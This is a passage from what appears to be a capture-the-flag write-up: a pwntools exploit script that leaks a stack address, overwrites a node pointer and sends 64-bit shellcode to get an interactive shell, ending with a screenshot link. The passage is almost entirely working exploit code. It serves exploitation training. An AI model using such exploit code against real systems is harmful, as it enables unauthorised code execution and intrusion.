p.sendlineafter("(15 bytes) Text for node 2: ",'\x00\x01')
debug(p,'pie',0x8E7)
p.recvuntil('node.next: ')
stack_addr=int(p.recv(14),16)
log_addr('stack_addr')
payload=b'a'*3+p64(0xdeadbeef)+p64(stack_addr+0x28)
p.sendline(payload)
pause()
payload=b'a'*0x34+shellcode_store('shell_64')
p.sendline(payload)
p.interactive()
```

![image-20240312103210949](./images/36.webp)
